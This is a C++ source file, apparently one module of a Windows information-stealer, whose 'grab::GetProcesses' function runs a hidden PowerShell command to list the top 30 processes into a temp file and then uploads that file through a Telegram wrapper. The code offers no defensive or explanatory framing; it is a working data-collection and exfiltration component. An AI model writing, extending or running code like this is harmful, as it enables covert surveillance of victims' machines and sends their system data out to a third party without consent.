#include "../wrappers/telegramwrapper.h"
#include "../debug.h"
#include "getprocesses.h"

#include <iostream>
#include <Windows.h>
#include <string>
#include <filesystem>
#include <vector>

namespace fs = std::filesystem;

namespace grab {
    void GetProcesses()
    {
        fs::path tempPath = fs::temp_directory_path() / L"processes.txt";

        std::wstring command = L"powershell.exe -NoProfile -NonInteractive -Command \"Get-Process | Sort-Object CPU -Descending | Select-Object -First 30 | Out-String\" > \"" + tempPath.wstring() + L"\" 2>&1";

        STARTUPINFOW si{};
        PROCESS_INFORMATION pi{};

        si.cb = sizeof(si);

        std::vector<wchar_t> cmd(command.begin(), command.end());
        cmd.push_back(L'\0');

        if (CreateProcessW(nullptr, cmd.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        {
            WaitForSingleObject(pi.hProcess, INFINITE);

            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);

            Telegram::PostFile(tempPath.string());
            Debug::Log("Got Processes!");
        }
    }
}